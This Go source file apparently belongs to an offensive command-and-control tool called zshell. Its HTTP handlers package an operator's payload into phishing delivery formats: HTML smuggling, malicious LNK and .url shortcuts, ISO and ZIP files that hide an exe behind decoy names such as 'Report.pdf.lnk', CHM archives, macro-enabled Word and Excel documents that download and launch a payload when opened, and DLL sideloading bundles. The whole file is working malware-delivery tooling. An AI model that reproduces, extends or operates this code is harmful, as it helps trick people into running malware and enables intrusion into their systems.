package server

import (
	"encoding/base64"
	"net/http"
	"path/filepath"
	"strings"

	"github.com/gin-gonic/gin"
	"github.com/r0si/zshell/internal/payload"
)

// handleGenerateDelivery wraps a payload as HTML smuggling, a .url shortcut,
// a cmd.exe LNK, a minimal ISO 9660 image, a CHM help archive, a ZIP archive
// holding a ZIP-icon shortcut + the hidden exe, a white-plus-black sideload
// zip, or a macro-enabled Word/Excel document (.docm/.xlsm) whose VBA project
// downloads and launches the payload URL on open.
func (s *Server) handleGenerateDelivery(c *gin.Context) {
	var req struct {
		Format   string `json:"format"` // html, url, lnk, iso, iso_lnk, chm, zip, docm, xlsm
		Filename string `json:"filename"`
		URL      string `json:"url"`
		Command  string `json:"command"`
		DataB64  string `json:"data_b64"`
		LnkName  string `json:"lnk_name"` // shortcut member for format=zip (default Report.zip.lnk)
		Title    string `json:"title"`    // visible document title for docm/xlsm
	}
	if err := c.ShouldBindJSON(&req); err != nil {
		respondError(c, http.StatusBadRequest, "invalid request")
		return
	}
	format := strings.ToLower(strings.TrimSpace(req.Format))
	filename := strings.TrimSpace(req.Filename)
	// A newline in a filename reaches the HTML download attribute and the ISO directory entry;
	// keep these fields single-line and free of path separators before any builder sees them.
	if strings.ContainsAny(filename, "\r\n\x00/\\") || strings.ContainsAny(req.Command, "\x00") {
		respondError(c, http.StatusBadRequest, "filename and command must be single-line text without path separators")
		return
	}
	if filename != "" {
		filename = filepath.Base(filename)
	}

	var (
		out      []byte
		outName  string
		mime     string
		buildErr error
	)
	switch format {
	case "html", "html_smuggle", "smuggle":
		raw, err := decodeOptionalB64(req.DataB64)
		if err != nil {
			respondError(c, http.StatusBadRequest, "invalid data_b64")
			return
		}
		if filename == "" {
			filename = "invoice.exe"
		}
		out = payload.BuildHTMLSmuggling(filename, raw)
		outName = "smuggle.html"
		mime = "text/html"
	case "url", "shortcut":
		if req.URL == "" {
			respondError(c, http.StatusBadRequest, "url is required")
			return
		}
		built, err := payload.BuildURLShortcut(req.URL)
		if err != nil {
			respondError(c, http.StatusBadRequest, err.Error())
			return
		}
		out = built
		outName = "target.url"
		mime = "application/internet-shortcut"
	case "lnk":
		if req.Command == "" {
			respondError(c, http.StatusBadRequest, "command is required")
			return
		}
		out, buildErr = payload.BuildCMDLnk(req.Command)
		outName = "shortcut.lnk"
		mime = "application/x-ms-shortcut"
	case "iso":
		raw, err := decodeOptionalB64(req.DataB64)
		if err != nil {
			respondError(c, http.StatusBadRequest, "invalid data_b64")
			return
		}
		if filename == "" {
			filename = "README.TXT"
		}
		out, buildErr = payload.BuildISO9660(filename, raw)
		outName = "drop.iso"
		mime = "application/x-iso9660-image"
	case "iso_lnk", "iso-lnk", "isolnk":
		raw, err := decodeOptionalB64(req.DataB64)
		if err != nil {
			respondError(c, http.StatusBadRequest, "invalid data_b64")
			return
		}
		if filename == "" {
			filename = "Report.pdf.exe"
		}
		lnkName := "Report.pdf.lnk"
		// filename is the hidden exe name
		out, buildErr = payload.BuildISOWithLNK(lnkName, filename, raw)
		outName = "Q3.iso"
		mime = "application/x-iso9660-image"
	case "chm":
		raw, err := decodeOptionalB64(req.DataB64)
		if err != nil {
			respondError(c, http.StatusBadRequest, "invalid data_b64")
			return
		}
		if filename == "" {
			filename = "document.pdf.exe"
		}
		out, buildErr = payload.BuildCHM("Default.htm", "Help", filename, raw)
		outName = "help.chm"
		mime = "application/vnd.ms-htmlhelp"
	case "zip":
		raw, err := decodeOptionalB64(req.DataB64)
		if err != nil {
			respondError(c, http.StatusBadRequest, "invalid data_b64")
			return
		}
		if filename == "" {
			filename = "Report.pdf.exe"
		}
		out, buildErr = payload.BuildZIPWithLNK(req.LnkName, filename, raw)
		outName = "Report.zip"
		mime = "application/zip"
	case "docm", "word", "word_docm", "macro_docm":
		if strings.TrimSpace(req.URL) == "" {
			respondError(c, http.StatusBadRequest, "url is required for docm macro documents")
			return
		}
		if filename == "" {
			filename = "update.exe"
		}
		out, buildErr = payload.BuildMacroDocument("docm", req.URL, filename, req.Title)
		outName = "document.docm"
		mime = "application/vnd.ms-word.document.macroEnabled.12"
	case "xlsm", "excel", "excel_xlsm", "macro_xlsm":
		if strings.TrimSpace(req.URL) == "" {
			respondError(c, http.StatusBadRequest, "url is required for xlsm macro documents")
			return
		}
		if filename == "" {
			filename = "update.exe"
		}
		out, buildErr = payload.BuildMacroDocument("xlsm", req.URL, filename, req.Title)
		outName = "workbook.xlsm"
		mime = "application/vnd.ms-excel.sheet.macroEnabled.12"
	default:
		respondError(c, http.StatusBadRequest, "format must be html, url, lnk, iso, iso_lnk, chm, zip, docm, or xlsm")
		return
	}
	if buildErr != nil {
		respondError(c, http.StatusBadRequest, buildErr.Error())
		return
	}
	s.LogAuditRecord(c, "generate_delivery", "generate", "", format+" "+outName, true, nil)
	respond(c, gin.H{
		"filename": outName,
		"mime":     mime,
		"data":     base64.StdEncoding.EncodeToString(out),
		"size":     len(out),
	})
}

// handleGenerateSideload validates an operator-supplied signed host EXE and a
// proxy DLL and returns a zip bundle whose proxy is named after one of the
// host's imports (white-plus-black sideload). Nothing is signed or executed;
// the host bytes are the operator's own.
func (s *Server) handleGenerateSideload(c *gin.Context) {
	var req struct {
		HostName  string `json:"host_name"`
		DLLName   string `json:"dll_name"`
		HostB64   string `json:"host_b64"`
		ProxyB64  string `json:"proxy_b64"`
		HostFile  string `json:"host_file"`
		ProxyFile string `json:"proxy_file"`
	}
	if err := c.ShouldBindJSON(&req); err != nil {
		respondError(c, http.StatusBadRequest, "invalid request")
		return
	}
	hostRaw, herr := base64.StdEncoding.DecodeString(strings.TrimSpace(req.HostB64))
	if herr != nil || len(hostRaw) == 0 {
		respondError(c, http.StatusBadRequest, "host_b64 must be base64 of the signed host EXE")
		return
	}
	proxyRaw, perr := base64.StdEncoding.DecodeString(strings.TrimSpace(req.ProxyB64))
	if perr != nil || len(proxyRaw) == 0 {
		respondError(c, http.StatusBadRequest, "proxy_b64 must be base64 of the proxy DLL")
		return
	}
	if len(hostRaw) > 64<<20 || len(proxyRaw) > 64<<20 {
		respondError(c, http.StatusRequestEntityTooLarge, "host or proxy exceeds the 64 MiB limit")
		return
	}
	info, verr := payload.ValidateSideloadPair(hostRaw, proxyRaw, req.HostName, req.DLLName)
	if verr != nil {
		respondError(c, http.StatusBadRequest, verr.Error())
		return
	}
	bundle, info, berr := payload.BuildSideloadBundle(hostRaw, proxyRaw, info.HostName, info.DLLName)
	if berr != nil {
		respondError(c, http.StatusBadRequest, berr.Error())
		return
	}
	s.LogAuditRecord(c, "generate_sideload", "generate", "", "sideload "+info.BundleName+" dll="+info.DLLName, true, nil)
	respond(c, gin.H{
		"bundle_name": info.BundleName,
		"data":        base64.StdEncoding.EncodeToString(bundle),
		"size":        len(bundle),
		"sideload":    info,
	})
}

func decodeOptionalB64(s string) ([]byte, error) {
	s = strings.TrimSpace(s)
	if s == "" {
		return []byte("Zshell"), nil
	}
	return base64.StdEncoding.DecodeString(s)
}
